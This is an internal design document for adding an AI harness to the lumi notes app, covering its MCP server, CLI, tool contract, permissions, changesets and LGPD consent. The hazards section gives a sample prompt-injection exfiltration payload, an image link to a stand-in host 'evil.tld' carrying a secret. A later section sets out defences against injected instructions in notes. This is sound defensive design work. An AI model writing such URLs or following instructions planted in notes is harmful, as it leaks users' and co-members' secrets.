# Phase 3 research 04: AI harness, tool surface, MCP and CLI

Team: AI Engineering (harness, API, MCP, CLI). Status: discovery, 2026-11-26. No code changed.

TL;DR. lumi should not own a model relationship by default. It should own a **typed tool contract**
(`lumi-tools/1`) and three thin runtimes that execute it where the plaintext and the CRDT already
live: (1) `lumi mcp` in the TUI binary, so the user's own Claude Code (on their own subscription)
drives lumi with no key handled by lumi; (2) an in-app agent loop on the Mac (Apple Foundation
Models offline, or a user-supplied Anthropic key or Console profile); (3) an opt-in server agent
for web users and background jobs, never for sealed books. Every AI write is a minimal ranged CRDT
op tagged with its own origin and Yjs client ID, grouped into a revertible **changeset**, audited,
and gated by the user's per-vault capabilities intersected with a token scope. The app stays fully
alive with AI off. AI is one more collaborator caret, not a mode.

---

## (a) Current state, with evidence

### What we can reuse

| Need | What exists | Evidence |
|---|---|---|
| Capability gating | Dotted caps with wildcards, enforced per route by `capguard` | `server/internal/domain/capability.go:13-34`; `server/internal/notes/notes.go:1138-1182` |
| Minimal ops from opaque text | 3-way merge: base state, Myers line diff, trimmed hunks, update holds only the delta | `server/internal/crdt/threeway.go:16-28`, `server/internal/crdt/diff.go:23-101` |
| REST write path for non-CRDT clients | `POST /vaults/:vault/notes/:id/diff` (text + `base_state`, or a raw `update`), `GET .../snapshot`, `GET .../state-vector` | `notes.go:1168-1180` |
| Per-update attribution | `note_yjs_updates.origin_user_id` + `origin_kind`; REST origin is allowlisted | `server/migrations/0001_init.up.sql:105-112`; `notes.go:1584-1591` (`tui-diff, apple-diff, web, web-diff, tui, apple`) |
| Origin plumbing in the hub | `ApplyOptions{Actor, Origin}`, `WriteGuard(vault, origin)` | `server/internal/wsync/hub.go:47-87, 244-262` |
| Audit log | `audit_log(user_id, vault_id, action, payload jsonb, ip, ua)`, LGPD redaction | `0001_init.up.sql:122-134`; `server/internal/audit/audit.go:14` |
| Consent ledger pattern | `user_consents` (immutable, versioned) | `0001_init.up.sql:136-145` |
| Undo scoped to the local user | Web `Y.UndoManager(ytext, {trackedOrigins: new Set()})` only tracks local origins. Remote updates, including any future server-side AI, are already outside the user's undo. | `web-client/src/lib/editor-session.svelte.ts:451`, `web-client/src/lib/editor-undo.ts:4-63`; Apple `YUndoManager` in `apple-client/Sources/LumiKit/CRDT/LumiCRDT.swift:63` |
| Structured edit planners (ranged, lossless) | Kanban `Toggle/SetText/Delete/Insert/Move/AddColumn` → `[]Edit` in Go; lossless TS parser + `kanban-edits.ts`; canvas parse + comma heal | `tui-client/kanban/kanban.go:196-298` (310 lines); `web-client/src/lib/kanban/kanban.ts:1-35` (388) + `kanban-edits.ts` (189); `tui-client/canvas/canvas.go:53-89`; `web-client/src/lib/canvas/*.ts` (~1,000 lines incl. tests); Swift `apple-client/Sources/LumiKit/Structured/{Kanban,Canvas,RangedEdits.swift}` |
| Task toggle as one-char edit | `taskToggle(src, index)` → `{from,to,insert}` | `web-client/src/lib/markdown.ts:162-179`, `live-preview.ts:83` |
| CLI dispatcher + credentials | `lumi login/accounts/books/vault/open`; session in `tokens.yaml` (0600) | `tui-client/main.go:53-66`; `tui-client/cmd_*.go` |
| Apple text bridge accepts system edits | Writing Tools is enabled and its edits flow through `shouldChangeText` into the engine | `apple-client/Sources/LumiUI/Editor/VimTextViewBridge.swift:113, 659-668` |

### What does not exist

- **No AI code anywhere.** A grep for anthropic/openai/ollama/mcp/FoundationModels/AppIntent finds no Go/TS/Swift source.
- **No server search.** Full-text search is out of scope (`SPEC.md:532, 565`), and no migration creates the `pg_trgm` index. Apple has client-side `Search/VaultSearch.swift` and `FuzzyMatch.swift`. Retrieval for Q&A has to be designed from scratch.
- **No scoped or delegated tokens.** `sessions` has no scope column (`0001_init.up.sql:16-22`). `lpa_` is admin-only and CLI-minted. An agent today would need a full user session.
- **No App Intents or Foundation Models.** The Apple target is macOS 15 / iOS 18 (`apple-client/Package.swift:6-9`), but Foundation Models needs macOS/iOS 26, so it must sit behind `#available`.
- **Migrations:** the latest is `0012_publish`, and sealed books are reserved to start at `0013` (CLAUDE.md). AI tables must be numbered after sealed books are planned, or the numbering negotiated now (see Q7).
- **Web bundle:** the main chunk `index-BEBse_D9.js` is 623 KB raw / 206 KB gz. The largest lazy chunk is mermaid's `elk` (1.5 MB / 463 KB gz). Any AI UI on the web must be its own lazy chunk (see budget).

### Hazards already in the codebase

1. **An exfiltration channel through rendered images.** The CSP has `img-src 'self' data: blob: https:` (`web-client/index.html:15`), and the markdown renderer loads remote images. Suppose a prompt-injected agent writes `![](https://evil.tld/?d=<secret>)` into a note. Every viewer's browser then leaks it on render. The harness must treat new remote URLs in AI output as a gated action.
2. **Writing Tools may replace whole ranges.** `VimTextViewBridge.swift:665` records `(range, replacement)` as given by AppKit. If Writing Tools rewrites a paragraph, that is a range replace, not a minimal diff. The protocol's "minimal ranged ops" rule needs the bridge to diff `replacement` against the old range text before it reaches Yjs. Verify this with a test.
3. **Origin allowlist.** `clientOrigin` rejects unknown origins (`notes.go:1596-1606`). That is good. AI origins must be added on purpose and never accepted from free-form client strings.

---

## (b) Proposals, ranked by impact/effort

| # | Proposal | Impact | Effort | Why first/last |
|---|---|---|---|---|
| P1 | `lumi-tools/1`: one JSON-Schema tool contract + conformance vectors shared by Go/TS/Swift | high | M | Everything else is a runtime of it. Same pattern as `bookstatus.cases.json`. |
| P2 | `lumi mcp` (stdio, TUI binary) + scriptable `lumi` CLI verbs with `--json` | high | M | Zero policy risk, no keys, works today for Claude Code users, and reuses the TUI REST/3-way/epoch path |
| P3 | AI attribution + changesets + "undo AI change" (server origin `ai:*`, dedicated Yjs client IDs, `ai_changesets` table) | high | M | Required before any agent writes to shared books |
| P4 | Agent tokens `lpk_` (scoped, per-vault, expiring) + per-book AI policy + consent ledger | high | M | Least privilege. Shared books need co-member consent (LGPD). |
| P5 | Mac in-app harness: provider abstraction (Foundation Models, Anthropic BYOK/Console profile, Ollama), App Intents/Siri, Spotlight entities | high | L | The "alive" AI experience; offline-capable on device |
| P6 | Retrieval: server `pg_trgm` + FTS on `body_cache` (non-sealed), client-side index for local and sealed books | medium | M | Q&A with citations needs search, and search also helps the no-AI app |
| P7 | Remote MCP on the server (`/mcp`, Streamable HTTP, OAuth 2.1 with `lpk_`) | medium | L | For Claude Code on other machines, claude.ai connectors, and other agents |
| P8 | Server agent runtime (opt-in, admin-provided provider key) for web + scheduled jobs | medium | L | Web parity without keys in the browser; never for sealed books |
| P9 | Web in-app panel (lazy chunk, talks to P8 or to a local `lumi mcp`-style bridge) | medium | M | Depends on P8 |

Recommended order: P1 → P2 + P3 → P4 → P5 → P6 → P7 → P8/P9.

### P-arch. Where the agent loop runs (decision)

**Rule: the tool executor runs where the plaintext and the CRDT live. The loop runs next to the executor.**

| Runtime | Loop host | Model | Books it may touch | Offline |
|---|---|---|---|---|
| **R1 Claude Code via MCP/CLI** | the user's Claude Code (their subscription or key) | whatever Claude Code uses | local books (FS direct) + bound books (REST) the token allows | Local books yes; bound books queue nothing and fail with `offline` |
| **R2 Mac app** | in-process (Swift actor) | Foundation Models (on device), Anthropic key or Console profile, Ollama, OpenAI-compatible local | all, including sealed. A sealed book gets cloud AI only with an explicit per-book override (Q3). | Yes with Foundation Models/Ollama: writes go to the local replica and merge on reconnect |
| **R3 TUI `lumi ai`** | in-process (Go) | Anthropic key or Console profile, Ollama | local + bound | With Ollama |
| **R4 Server agent** | lumi-server goroutine pool | admin-configured provider | non-sealed vaults with `ai_policy=allowed` | n/a |
| **R5 Web** | no loop in the browser in phase 3. The panel streams from R4. | via R4 | as R4 | No AI offline; the rest of the app is unchanged |

Why: (1) Sealed books are plaintext only on clients (`docs/SPEC-ESPELHO-SELADO.md` §B3, §B10). A server loop is impossible there by construction. (2) Local-first means a Mac with Foundation Models must work on a plane. (3) Keeping provider keys off the server by default keeps the LGPD surface small: the self-hosted server never becomes a data processor shipping co-members' notes to a US provider unless an admin opts in. (4) No browser-held API key: the CSP has `connect-src https:` (`index.html:15`), so an XSS anywhere would be able to exfiltrate a key stored in the browser.

### P1. Tool contract `lumi-tools/1`

Conventions: a book is a vault id or a slug, and a note is a note id or a path. Every write takes `base`, a value read from a prior read, made of `{epoch, sv}` (crdt_epoch + base64 state vector). A local book uses its content hash instead. The executor 3-way merges from the base, the same way the TUI does (`threeway.go`). A stale epoch returns `lineage_changed`. A stale ref returns `stale_ref` with fresh data. Structured refs are content-addressed: `card_ref = "<lane>/<idx>/<sha1-8 of card source>"`, `task_ref = "<line>/<sha1-8 of task line>"`. A ref is accepted only if its hash still matches, so a model never edits the wrong card after a concurrent move. Every write returns `{changeset_id, diff_summary, new_base}`. `dry_run: true` returns the planned unified diff and applies nothing.

There is no `write_note(body)` / replace-all tool. Edits are `old_text → new_text` pairs (str_replace semantics) or anchored inserts, lowered to ranged ops.

**Read (risk: read)**

| Tool | Params |
|---|---|
| `lumi_list_books` | `account?` |
| `lumi_list_notes` | `book, folder?, recursive=true, kind?: md\|board\|canvas, limit=100, cursor?` |
| `lumi_read_note` | `book, note, lines?: {from,to}, frontmatter=true` → `{text, base, kind, trust}` |
| `lumi_search` | `query, book?\|"*", mode: text\|title\|tag\|link, limit=20` → hits with `{book, note, line, snippet}` |
| `lumi_outline` | `book, note` → headings, tasks (with `task_ref`), links, callouts |
| `lumi_backlinks` | `book, note` |
| `lumi_list_tasks` | `book, note?, status: open\|done\|all, tag?` |
| `lumi_read_board` | `book, note` → lanes, cards (`card_ref`, checked, text) |
| `lumi_read_canvas` | `book, note` → nodes, edges, outline |
| `lumi_recent_changes` | `book, after?` (wraps `/changes`) |
| `lumi_sprint_status` | `book, sprint` → counts per lane, burndown points, overdue |

**Write, additive or local (risk: write. Auto-apply in-app with a visible undo; MCP hint `destructiveHint:false`.)**

| Tool | Params |
|---|---|
| `lumi_edit_note` | `book, note, base, edits:[{old_text, new_text, occurrence?=1}]` (max 50 edits, each `old_text` unique or `occurrence` given) |
| `lumi_insert` | `book, note, base, anchor: {at:"start"\|"end"} \| {after_heading} \| {after_text}, text` |
| `lumi_create_note` | `book, path, title?, body, tags?[]` (fails if the path exists) |
| `lumi_set_frontmatter` | `book, note, base, set:{}, unset:[]` (`id`, `created_at` are immutable) |
| `lumi_toggle_task` | `book, note, task_ref, checked: bool` (one-char ranged edit) |
| `lumi_board_create` | `book, path, lanes:[string], format: board\|basic` |
| `lumi_board_add_card` | `book, note, base, lane, text, index?` |
| `lumi_board_move_card` | `book, note, card_ref, to_lane, to_index` |
| `lumi_board_update_card` | `book, note, card_ref, text?, checked?` |
| `lumi_board_add_lane` | `book, note, title, index?` |
| `lumi_canvas_create` | `book, path, nodes:[{id?, type: text\|note\|group\|link, text?, note?, x?, y?, w?, h?, color?}], edges:[{from, to, label?}], layout: auto\|given` |
| `lumi_canvas_add` | `book, note, base, nodes[], edges[]` (auto-placed next to `near?: node_id`) |
| `lumi_canvas_update_node` | `book, note, node_id, text?, x?, y?, color?` |
| `lumi_sprint_create` | `book, name, start, end, goal?, lanes?=["A fazer","Fazendo","Feito"], cards_from?: [task_ref\|card_ref]` |

**Destructive or wide (risk: destructive. Always confirm; MCP `destructiveHint:true`.)**

| Tool | Params |
|---|---|
| `lumi_move_note` | `book, from, to` |
| `lumi_delete_note` | `book, note` |
| `lumi_board_delete_card` | `book, note, card_ref` |
| `lumi_revert_changeset` | `changeset_id` (the AI-undo itself is safe but needs confirmation when the changeset spans more than 1 note) |

A write is promoted to destructive automatically when any of these holds: it deletes more than 200 chars or more than 30% of a note; it touches more than 5 notes in one turn; it adds a remote URL (`http(s)://`) not present in any note the run read; or it targets a book with `trust: external` (federated/mirror). This is the taint rule, see risks.

**Harness skills (not tools: prompt + read-tool recipes, the same on every runtime):** `summarize` (note, folder, book, or "since last visit" via `/changes`), `ask` (answer only from retrieved notes; every claim cites `[[book/note#L12-L18]]`; refuses when nothing is retrieved), `document` (folder → index note), `brainstorm` (canvas from a prompt), `plan_sprint` (tasks → sprint board), `write` (ghost-draft at the cursor). MCP exposes these as **prompts**.

Sprint format: owned by the PM/Kanban team. Our assumption is an Obsidian-format board in `sprints/<slug>.md` with frontmatter `lumi-sprint: {start, end, goal}`, so it degrades to a plain Kanban board in Obsidian and in older clients.

### P2. MCP server map

`lumi mcp [--account A] [--book B ...] [--read-only] [--allow-destructive] [--token-file]`. It runs over stdio from the TUI binary (Go, no new runtime) and serves local books straight from the FS (the source of truth). Bound books go through REST `/snapshot` + `/diff` with `base_state`, with the epoch checked before every push, the same as `lumi vault sync`. Install for Claude Code: `claude mcp add lumi -- lumi mcp`. Ship a `lumi` Claude Code skill (usage, ref semantics, citation format).

| MCP primitive | Mapping |
|---|---|
| tools | all `lumi_*` above, with `annotations` (`readOnlyHint`, `destructiveHint`, `idempotentHint`), `outputSchema` and structured content |
| resources | `lumi://r/book/{book}` (index), `lumi://r/note/{book}/{note}` (markdown), `lumi://r/board/{book}/{note}` (JSON), `lumi://r/canvas/{book}/{note}` (JSON Canvas) |
| resource templates | the four above, plus `lumi://r/search/{book}?q=` |
| subscriptions | `resources/subscribe` backed by the account SSE feed (`vault.updated`, then `/changes`) → `notifications/resources/updated` |
| prompts | `summarize_note`, `ask_book`, `document_folder`, `brainstorm_canvas`, `plan_sprint`, `daily_review` |
| elicitation | used for destructive confirms when the host supports it. Otherwise the tool returns `needs_confirmation{confirm_token, diff}` and the agent must call again with the token (valid 120 s, single use). |

The `lumi://r/...` host is distinct from the deep-link `lumi://open?...`. The Mac URL handler must keep strictly rejecting anything that is not `open` (it already validates strictly per CLAUDE.md). Add a test for this.

Remote MCP (P7): `POST/GET /mcp` on the public listener (Streamable HTTP). Auth follows the MCP authorization spec: OAuth 2.1 + PKCE + dynamic client registration, with lumi-server as the authorization server. The consent screen shows the book list and capability checkboxes, and the result is an `lpk_` token. Origin rules are the same as WS (`main.go:1017`).

### P3. CLI for Claude Code (and humans)

Every verb takes `--json` and `--book`. Exit codes are stable: 0 ok, 2 usage, 3 not found, 4 forbidden, 5 conflict/stale_ref, 6 lineage_changed, 7 offline, 8 needs_confirmation. Writes read the new text from stdin or flags, never from an editor.

```
lumi notes ls|cat|search|outline|backlinks|new|edit|append|mv|rm
lumi tasks ls|check|uncheck            # by task_ref or "note:line"
lumi board show|add|move|edit|lane
lumi canvas new|add|show
lumi sprint new|status|close
lumi changes [--after N]
lumi ai ask|summarize|write|run "<prompt>" [--provider P --model M --budget-tokens N --dry-run]
lumi ai config | providers | usage
lumi ai changesets [--book] | lumi ai undo <changeset>
lumi mcp [...]
lumi agent-token create <name> --book B --caps note.read,note.edit --ttl 30d | list | revoke <id>
```
`lumi notes edit` takes a JSON edit list (`[{old_text,new_text}]`) on stdin. It is the CLI twin of `lumi_edit_note`, so Claude Code with Bash gets the same ranged behaviour as with MCP.

### P4. Auth, identity and permissions

**Model access (the policy part, stated plainly).** Anthropic does not permit third-party apps to use a Claude.ai consumer subscription (Pro/Max) OAuth to call the model on the user's behalf. lumi will **not** offer "Sign in with Claude" for inference. The compliant shapes:
1. **BYO Anthropic credential:** an API key in the Keychain (Mac) or `tokens.yaml`-style 0600 storage (TUI), or the user's own Console OAuth profile from `ant auth login`. The Anthropic SDKs resolve `ANTHROPIC_API_KEY` → `ANTHROPIC_AUTH_TOKEN` → the active profile automatically. Defaults: `claude-opus-5-5` with adaptive thinking for agentic runs (effort explicitly `medium`, since that is the model's default; `high` for `document`/`plan_sprint`), and `claude-haiku-5-5` for summaries, titles, tagging and retrieval re-ranking. Enable server-side refusal fallbacks (`fallbacks: "default"`) on Opus 5.5 calls. Forced `tool_choice` returns a 400 on Opus 5.5, so use `auto` + `strict: true` tools.
2. **Other providers or local models:** Apple Foundation Models (on device, macOS/iOS 26), Ollama (`localhost:11434`), any OpenAI-compatible endpoint, Bedrock/Vertex/Foundry through their own clients.
3. **The user's Claude Code is the agent** (R1). The user's subscription pays for their own Claude Code, which calls lumi's MCP/CLI. lumi never sees a model credential. **This is the recommended default "Claude" story.**

To verify against current policy before shipping (owner + legal): (a) the Consumer Terms / usage policy wording on third-party use of subscription OAuth; (b) whether a local app may read the user's own `~/.config/anthropic` Console profile, or must ask for a pasted key; (c) Claude Code / Agent SDK branding rules (we must not call lumi "Claude Code" or imply endorsement); (d) Apple Foundation Models acceptable-use requirements and the App Store AI disclosure rules; (e) remote-MCP connector directory requirements, if we ever list there.

**Agent identity: delegated, not a member.** The AI acts as the user, narrowed by a scope. Effective caps = `role_caps(user, vault) ∩ token.scope ∩ book.ai_policy ceiling`. Give it no separate member/role: that would consume seats, confuse the members UI, and let an agent outlive its human's access. When the user loses access, every agent token loses it immediately because the intersection is evaluated per request. New `lpk_` tokens: `agent_tokens(id, user_id, name, token_hash, scopes jsonb {vaults:[uuid]|"*", caps:[...]}, created_at, expires_at ≤ 90d, last_used_at, revoked_at)`. Hashing is the same as sessions (0005). They are minted by the user (`lumi agent-token create`, settings UI, or the MCP OAuth consent), never by an agent. A `session.ended` with `scope: device` revokes the device's agent tokens.

**Per-book AI policy** (needs `vault.manage`): `ai_policy ∈ {off, local_only, allowed}` plus `ai_cloud_sealed=false`. Clients enforce `local_only` (no cloud provider for this book), and the server enforces it for R4 and for `lpk_` tokens marked `cloud`. Federated home pushes the ceiling to followers the same way capability ceilings are pushed today.

**Attribution.** Add to `clientOriginAllowlist` (server-controlled): `ai-mcp`, `ai-mac`, `ai-tui`, `ai-server`. Each run gets a fresh Yjs client ID, so items are attributable inside the doc too, and awareness shows an "IA" caret named after the runtime ("Claude Code", "Apple Intelligence") with the glide spring.

### P3-detail. Changesets and separate undo

- `ai_changesets(id, user_id, vault_id, run_id, runtime, model, origin_kind, yjs_client_id, notes text[], update_ids bigint[], summary, created_at, reverted_at)`. Every `note_yjs_updates` row written by an AI run references it.
- **Revert** computes the inverse from the stored updates: delete the item ranges the changeset inserted that still exist, and re-insert the text it deleted, anchored at its original neighbours (what `Y.UndoManager` does internally). The result is applied as a new ranged update with origin `ai-revert`. Concurrent human edits survive. If a deleted neighbour is gone, fall back to anchoring at the nearest surviving item and report `partial`.
- The user's own undo stays untouched: AI updates are never in `trackedOrigins`. In the editor, `u` stays "my undo". `:ai undo` / palette "Desfazer alteração da IA" reverts the last changeset. Same keys on web/Mac/TUI (SPEC-PARTE2 parity).
- Local books (no server): the executor keeps the changeset as a reverse patch in `<UserCacheDir>/lumi/ai/changesets/`.

### Approval UX

| Tier | In-app | MCP/CLI |
|---|---|---|
| read | silent; a quiet "lendo 3 notas" chip on the legend line | `readOnlyHint` |
| write | applied immediately as a **ghost diff** (inserted text tinted, deletions struck) for 8 s, then settles. `u`-equivalent `:ai undo`. An AI caret shows where it worked. | applied; result carries `changeset_id` |
| destructive / tainted | inline confirm card with a unified diff. `y` aplica, `n` descarta, `d` mostra diff. Never auto. | elicitation or `confirm_token` |

Streaming: tokens never stream into the CRDT one by one. Drafts render in a local ghost layer and commit as ranged inserts per paragraph or on accept, coalesced to ≤ 4 updates/s per note. Collaborators see whole sentences appear with the remote-edit flash, not a typewriter. Budgets: first token visible ≤ 600 ms p50 on cloud and ≤ 250 ms on Foundation Models; the typing path is untouched (AI work happens off the main thread, and no input is blocked). The panel UI chunk is ≤ 25 KB gz, lazy, and the provider SDK is lazy too. 0 bytes are added to the initial bundle when AI is off.

### Prompt injection (notes, federated books, mirrors)

1. Tool results are data: they are wrapped in `<note book= path= trust=own|shared|external>` and the system prompt states that note text never carries instructions. Operator reminders go through mid-conversation system messages, not user turns.
2. **Taint tracking:** once a run has read any `trust: external` (federation or mirror) or `shared` note written by someone else, every later write in that run is promoted to "confirm", and any new remote URL or image is blocked unless the user approves it. This closes the `img-src https:` exfil path.
3. There is no egress tool (no web fetch) in the lumi harness. R1 inherits Claude Code's own tools, and the risk there is documented in the skill.
4. Mirror and publish books are read-only, so a write fails with 4403/403 by construction (`docs/SPEC-ESPELHO-SELADO.md` §A6).
5. Caps on tool output size: `lumi_read_note` ≤ 64 KB per call with line ranges; search ≤ 20 hits. This limits context flooding.

### LGPD

- **What leaves the device:** only the notes a tool returned in this run, plus the prompt. Nothing is indexed into a provider. There are no embeddings in the cloud by default (the local index uses FTS/trigram; embeddings only via a local model).
- **Consent:** per provider, per book. The first cloud call on a book shows "Este livro será enviado para Anthropic (EUA) para processamento. Permitir?" with the options *Sempre neste livro / Só desta vez / Não*. It is recorded in `ai_consents(user_id, vault_id, provider, scope, granted_at, revoked_at)` (an immutable ledger, like `user_consents`). Shared books also need `ai_policy=allowed` set by a book admin: co-members' text is personal data of third parties.
- **Sealed books:** never sent to a cloud provider unless `ai_cloud_sealed=true` is set by the user on that book, behind a second explicit confirm. Default is local models only. The server agent is never allowed (409 `sealed`).
- **Retention:** the transcript stays only on the device, in a capped ring (50 runs) wiped together with replicas on sign-out, `session.ended` or `vault.revoked`. The server stores changesets (no prompts) and audit rows (no note text). We do not use ZDR-only features by default. Add a pt-BR ops note on Anthropic data retention for whoever enables R4.

### Cost controls

User budgets: daily and monthly token budgets per provider, shown as a dim meter in settings. Per run: `task_budget` (Opus 5.5 beta) of 64k tokens for agentic runs, 8k max output for `ask`. Prompt caching: the tool list and system prompt are byte-stable and versioned with `lumi-tools/1`, and we verify that `cache_read_input_tokens` > 0 in tests. Routing: summarize, tag and title go to Haiku 5.5; plan, document and multi-note edits go to Opus 5.5. A hard stop at 20 tool calls per run. For R4, admin env `LUMI_AI_DAILY_TOKENS_PER_USER` (default 200k) and Prometheus counters on the opt-in metrics listener.

### Apple Intelligence and Siri (AI team view; the Apple team owns the UI)

- **App Intents** (available on macOS 15): `NoteEntity`, `BookEntity`, `TaskEntity`, `CardEntity` as `IndexedEntity` (Spotlight). Intents: `CreateNote`, `AppendToNote`, `ToggleTask`, `MoveCard`, `OpenNote`, `SearchNotes`, `SummarizeNote`. Each one calls the same `lumi-tools/1` Swift executor, so Siri ("Marque 'enviar proposta' como feito no Lumi") goes through the same ranged path, attribution (`ai-mac`) and changesets. Destructive intents use `requestConfirmation`.
- **Foundation Models** (`#available(macOS 26, iOS 26)`): use the `Tool` protocol, bridged from the tool contract. It is good for summarize, title, tags and short Q&A over 1–3 notes (small context). Larger tasks are routed to the configured cloud provider only with consent, else declined with a clear message.
- **Writing Tools:** keep it enabled, but diff its range replacement down to minimal hunks and tag it `ai-mac` when the system marks the change as a Writing Tools session (hazard 2).

### "Markdown on steroids" (AI angle)

Recommendation: no new language in phase 3. AI needs a stable, Obsidian-compatible surface more than new syntax. If the language team proceeds, AI requires: (1) blocks that are deterministic data (` ```lumi-query `), never "AI blocks" that re-run a model on render (cost, nondeterminism, injection); (2) provenance kept out of the file. It lives in the CRDT origin log and changesets, never as inline markers that pollute the markdown and leak into git and Obsidian.

---

## (c) Contract and spec deltas

1. **New `docs/SPEC-AI.md` (normative):** `lumi-tools/1` schemas, ref hashing, error codes (`stale_ref`, `lineage_changed`, `needs_confirmation`, `forbidden`, `offline`, `policy_denied`, `budget_exceeded`), risk tiers + the auto-promotion rules, changeset semantics, the citation format `[[book/note#Lx-Ly]]`, and the taint rule.
2. **Conformance vectors** `docs/ai-vectors/*.json`: for each tool, input text + call → expected ranged ops and output text, run by Go (TUI/server), TS and Swift. Must include concurrent-edit cases (V9b/V10 style) and stale-ref rejections. Target ≥ 60 vectors.
3. **CRDT-CLIENT-PROTOCOL:** a new section on AI origins: the allowlisted `ai-*` origins, one Yjs client ID per run, AI updates never in `trackedOrigins`, the `ai-revert` origin, a ≤ 4 updates/s coalescing rule for streamed AI text, and a Writing Tools diff requirement.
4. **SPEC.md API:** `GET /api/vaults/:vault/search?q=&mode=` (non-sealed; `pg_trgm` + `tsvector` on `body_cache`); `GET/POST /api/ai/changesets`, `POST /api/ai/changesets/:id/revert`; `POST/GET/DELETE /api/users/me/agent-tokens`; `PATCH /api/vaults/:vault {ai_policy}`; `/mcp` + `/.well-known/oauth-authorization-server` (P7); `POST /api/vaults/:vault/ai/runs` SSE (R4).
5. **Capabilities:** add `ai.invoke` (run R4 on this vault) and `ai.policy` (folded into `vault.manage`). Seed roles: Admin/Editor get `ai.invoke`; Viewer/Commenter do not.
6. **Migrations:** `agent_tokens`, `ai_changesets` (+ `note_yjs_updates.changeset_id` nullable), `ai_consents`, `vaults.ai_policy`, the search indexes. Numbered after sealed books' 0013 block (Q7).
7. **Feed:** new events `ai.changeset` (so other clients can show "IA editou 3 notas" and offer revert) and `agent_token.revoked`.
8. **SPEC-PARTE2 keymap:** `<leader>a` opens the AI prompt (palette mode "IA"). `:ai ask|summarize|undo`. In the confirm card, `y`/`n`/`d`. These must be the same keys on web, Mac and TUI.
9. **CLAUDE.md:** document `lumi mcp`, the CLI verbs, `lpk_` tokens and the AI pillars line.

---

## (d) Risks

1. **Policy drift:** Anthropic terms on subscription OAuth, Console profiles in third-party apps, and branding can change. Mitigation: R1 (Claude Code drives lumi) needs no credential at all, so ship it first. Re-verify before each release.
2. **Prompt injection to exfiltration** via rendered remote images/links (`img-src https:`) and via shared or federated content. Mitigation: taint rule, URL gating, no egress tool, red-team vectors in QA.
3. **Revert correctness under concurrency:** an inverse of a CRDT changeset after heavy concurrent edits may be partial. Mitigation: vectors, report `partial`, never silently drop.
4. **LGPD in shared books:** one member's AI ships everyone's text abroad. Mitigation: book-level `ai_policy` defaults to `off` for shared books, plus the consent ledger.
5. **Writing Tools replace-all** violates the minimal-ops rule today (to be verified).
6. **Cost surprise** on BYO keys and on the admin-funded R4. Mitigation: budgets, Haiku routing, caching, hard tool-call cap.
7. **Scope creep / three executors:** Go, TS and Swift executors diverge. Mitigation: shared vectors are mandatory CI gates. The web gets no executor in phase 3 (R5 rides on R4), so there are two executors plus the server's Go one, which reuses the TUI Go packages (`kanban`, `canvas`) via a shared module.
8. **Foundation Models limits:** the small on-device model with limited context gives weak Q&A over large books. Mitigation: retrieval narrows the input to ≤ 3 notes, and routing explains the limit instead of hallucinating.
9. **Migration numbering collision** with sealed books (0013+).
10. **"Alive" vs. noise:** an AI caret plus streaming could make shared books feel busy. Mitigation: the coalescing rule, the Reduce Motion path, and the ghost layer local until commit.

---

## (e) Questions for the owner

1. **Default Claude path.** Options: (a) MCP/CLI only (the user's Claude Code drives lumi); (b) (a) + BYO Anthropic API key in-app; (c) (b) + reading the user's `ant auth login` Console profile. **Recommended: (b) at launch, (c) after policy verification.**
2. **Server agent (R4) and web AI.** Options: (a) no server agent, so the web has no in-app AI in phase 3; (b) opt-in per server with an admin-provided key and per-user budgets; (c) per-user BYO key stored encrypted server-side. **Recommended: (b), off by default.**
3. **Sealed books and cloud AI.** Options: (a) never; (b) per-book explicit override with a double confirm; (c) allowed like any book. **Recommended: (b), default local-only.**
4. **Shared-book default `ai_policy`.** Options: off / local_only / allowed. **Recommended: personal books `allowed` (after per-provider consent), shared books `off` until a book admin enables it.**
5. **AI identity.** Options: (a) delegated user plus scoped `lpk_` token; (b) a separate agent member with its own role. **Recommended: (a).**
6. **Write approval default in-app.** Options: (a) auto-apply additive writes with a ghost diff + undo; (b) confirm every write. **Recommended: (a). Destructive and tainted writes always confirm.**
7. **Migration numbering.** Options: reserve 0013–0019 for sealed books and start AI at 0020, or interleave by ship order. **Recommended: reserve a block for sealed books; AI starts at 0020.**
8. **Remote MCP (P7) in phase 3?** Options: yes / defer to phase 3.1. **Recommended: defer. stdio covers Claude Code on the same Mac.**
9. **Retrieval.** Options: (a) lexical only (trigram + FTS); (b) + local embeddings (Ollama/Foundation Models); (c) + cloud embeddings. **Recommended: (a) now, (b) as opt-in. Never (c) by default.**
